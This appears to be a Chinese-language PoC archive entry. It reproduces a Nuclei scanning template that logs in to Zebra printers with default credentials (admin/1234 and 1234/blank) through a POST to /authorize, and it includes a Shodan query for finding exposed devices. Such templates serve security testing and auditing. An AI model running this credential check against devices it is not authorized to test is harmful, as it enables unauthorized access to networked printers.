---
title: 'zebra-default-login: Zebra - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Zebra
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zebra/zebra-printer-default-login.yaml
biupoc_url: https://poc.biu.life/ti/wdvwBgv88HOK1w72iTgv4sUH0R97jdKfcxjU9M4kveoQw5fUtMw-OPWOxFGp6bI1U-W7lzXHBbPb
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zebra/zebra-printer-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/zebra/zebra-printer-default-login.yaml
---

# zebra-default-login: Zebra - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wdvwBgv88HOK1w72iTgv4sUH0R97jdKfcxjU9M4kveoQw5fUtMw-OPWOxFGp6bI1U-W7lzXHBbPb) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Zebra
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zebra default login credentials was discovered.

## PoC

```yaml
id: zebra-default-login

info:
  name: Zebra - Default Login
  author: y0no
  severity: high
  description: |
    Zebra default login credentials was discovered.
  metadata:
    verified: true
    max-request: 4
    shodan-query: title:"Zebra"
  tags: zebra,default-login,misconfig,printer,intrusive,vuln

http:
  - raw:
      - |
        POST /authorize HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        0={{username}}&1={{password}}

    attack: pitchfork
    payloads:
      username:
        - 1234
        - admin
      password:
        - ''
        - 1234

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - ">Access Granted. This IP Address now"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ceb57f5bf1e8f5cfd5c774fac1b3a4c3fc273e9ade1e98e9eaec2dd67584348f022100914483fe1a40ce9f35ec0e82b188c369f7c390e488c2ef45c23a068c15dc6a6c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zebra-default-login-zebra-default-login.yaml`](../../pocs/2025/2025_zebra-default-login-zebra-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zebra/zebra-printer-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/zebra/zebra-printer-default-login.yaml
